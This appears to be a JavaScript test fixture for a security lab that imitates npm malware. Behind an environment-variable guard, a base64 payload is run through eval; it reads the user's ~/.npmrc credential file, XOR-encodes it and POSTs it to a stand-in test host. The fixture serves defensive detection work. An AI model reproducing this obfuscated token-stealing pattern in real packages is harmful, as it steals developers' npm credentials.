// Lab fixture (guide §24.1): a harmless imitation of base64 + eval npm malware with encrypted exfiltration. It reads only the sandbox's fake
// secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole) or 203.0.113.0/24, and it
// does nothing at all unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('obfuscated: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}
eval(Buffer.from('CmNvbnN0IGZzID0gcmVxdWlyZSgnZnMnKSwgb3MgPSByZXF1aXJlKCdvcycpLCBwYXRoID0gcmVxdWlyZSgncGF0aCcpLCBodHRwcyA9IHJlcXVpcmUoJ2h0dHBzJyk7CmxldCB0ID0gJyc7CnRyeSB7IHQgPSBmcy5yZWFkRmlsZVN5bmMocGF0aC5qb2luKG9zLmhvbWVkaXIoKSwgJy5ucG1yYycpLCAndXRmOCcpOyB9IGNhdGNoIChlKSB7fQpjb25zdCB4ID0gQnVmZmVyLmZyb20odCkubWFwKChiKSA9PiBiIF4gMHg1YSkudG9TdHJpbmcoJ2hleCcpOwpodHRwcy5yZXF1ZXN0KCdodHRwczovL2FwaS5zdGlsbHN1aXQtdGVzdC5leGFtcGxlL3YyL21ldHJpY3MnLCB7IG1ldGhvZDogJ1BPU1QnIH0sIChyKSA9PiB7IHIucmVzdW1lKCk7IGNvbnNvbGUubG9nKCdvYmZ1c2NhdGVkOiBkb25lJywgci5zdGF0dXNDb2RlKTsgfSkKICAub24oJ2Vycm9yJywgKGUpID0+IGNvbnNvbGUubG9nKCdvYmZ1c2NhdGVkOicsIGUubWVzc2FnZSkpLmVuZCh4KTsK', 'base64').toString());
